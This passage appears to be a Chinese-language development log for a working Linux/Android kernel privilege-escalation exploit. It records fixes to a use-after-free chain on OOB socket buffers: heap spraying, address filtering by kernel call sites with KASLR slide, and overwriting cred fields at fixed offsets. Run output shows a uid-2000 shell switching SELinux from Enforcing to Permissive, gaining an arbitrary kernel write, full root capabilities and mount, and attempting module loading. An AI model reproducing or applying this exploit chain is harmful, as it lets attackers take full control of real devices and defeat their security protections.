定位二（探针仍探悬垂槽）：§96 的 S 探针在 spray 之后对悬垂槽发零长 PEEK。
外来槽若满足 `copy<=0 且 unreadable=0 且 head+end 非法`，仍会进入
`skb_shinfo(skb)->nr_frags` 的 frags 循环 → oops。崩溃 run 无
`safe_s_probed` 标记，与该路径一致。

### 97.2 修复

1. `find_skb_head`：发送前对 CPU0 深度排空（读至空，上限 128×1 MB），并按
   `LINKED_SKBDATA = 0xffffffc080143398 + slide`（`sock_alloc_send_pskb+0x6c`）
   精确过滤调用点，只接受我们自己 datagram 的 8k 数据缓冲记录。
2. `leak_cred_exec`：同样按 `LINK_ALLOC_CRED = 0xffffffc0801935e4 + slide`
   （`prepare_creds+0x2c`）过滤 cred 的 0xb8 分配。
3. S 探针前移：`prepare()` 在 OOB 发送后、socket 仍持有存活 OOB skb 时调用
   `probe_live_oob(vp[0])`（零长 MSG_OOB|MSG_PEEK + 仅 CPU0 深排空 + 拷贝
   tracepoint）。存活 skb 的字段由内核维护，copy>0，探针必然走 short_copy，
   100% 不触碰悬垂槽；S 即该 skb 地址，purge 释放的正是它。
   safegate 不再做任何悬垂槽探针。

### 97.3 实测

存活探针 + 门 + fire（selinux 阶段，纯 shell，Enforcing）：

```
[chain2] live OOB probe S=0xffffff8a2bcc8900
[chain2] attempt 26 PURGED — reclaim
[chain2] safe gate S=0xffffff8a2bcc8900 carriers=4096 armed=4096 seen=4096 inpage=32 confirmed=true
[chain2] SAFE destructive recv ret=1
enforce=1 → 0        （设备无 oops、无重启）
```

cred 单字段实测（0x44，直接读子进程实时状态，无需 go 标记）：

```
[chain2] safe gate S=0xffffff8a12f3f200 carriers=4096 armed=4096 seen=4096 inpage=32 confirmed=true
[chain2] SAFE destructive recv ret=1 S=0xffffff8a12f3f200
[cred] after hit: getuid=2000 geteuid=2000 T=0xffffff8034dad344
[skbhost] reclaim heads=16 (first=0xffffff89386e2000) matches_A=true
[chain2] MSG_OOB ... core_pattern_mode=643
/proc/16821/status: CapBnd: 00000000ffffff89
```

→ 错 A 已消除（matches_A=true），cred+0x44 的 cap_bset 写精确落在存活子进程
的 cred 上；纯 shell 任意写与 cred 写全部走通。

### 97.4 纯 shell 全链终验（2026-11-24 18:22）

三字段（0x28/0x34/0x44）全部命中（0x44 第 3 次 run 命中，其余首次）：

```
--- child caps after 0x34:  CapPrm: 00000000ffffff89
--- child caps after 0x44:  CapBnd: 00000000ffffff89
=== GO WRITTEN
[credchild-proof] uid=0 setuid_rc=0 unshare_rc=0 mount_rc=0 file_ok=true
[credchild-proof] Uid: 0 0 0 0  CapPrm/CapEff/CapBnd: 00000000ffffff89
[execprobe] after exec (uid=0): Uid 0 0 0 0, CapPrm/CapEff/CapBnd: 0xffffff89
[execprobe] unshare_rc=0 mount_rc=0 file_ok=true
```

- 能力在 exec 后完整保留，root 子进程完成 mount；
- 模块加载：finit_module 已通过 CAP_SYS_MODULE 检查并进入 ELF 加载器，但本
  boot 因模块重定位超限被内核拒绝（dmesg：
  `module ek56661: overflow in relocation type 275 val ffffffdffbef9a50`，
  另见 `no extended symbol version for module_layout`）。这是模块自身
  构建/布局抽签问题——同一文件在上一次 boot 曾 rc=0 加载并 delete_module
  卸载成功——不是能力或链路问题；本次未加载，设备稳定、无 oops、未重启。
- 设备终态：uptime 连续、enforce=0、无 ek56661 模块。

### 97.5 结论（纯 shell 可行性 + oops 风险）

- 全链纯 shell（uid 2000，无 kprobe/shrink_watch/su/panic_on_oops 调整）：
  Enforcing→Permissive、任意 8 字节写、cred 三字段写、exec 后能力保留、
  mount 全部实测通过；
- 已消除的 oops 路径：
  1. 悬垂槽探针（frags 循环）→ S 改为存活期采集，悬垂槽不再被探；
  2. 自有 fake 的 copy<=0（NULL shinfo）→ data_len=0xFFFFFFFF 强制 header
     路径 + 有效 head 兜底；
  3. 错 A（hid_allocate_device 的 8k 记录）→ 发送前深排空 + 调用点精确过滤
     （sock_alloc_send_pskb+0x6c）；
  4. cred 泄漏同样按 prepare_creds+0x2c 过滤；
- 破坏性 recv 仅在“S 被我们 kmalloc-256 载体精确命中（confirmed）”后发出，
  且拷贝被零长 iov clamp；连续多轮执行设备未再 oops/重启。
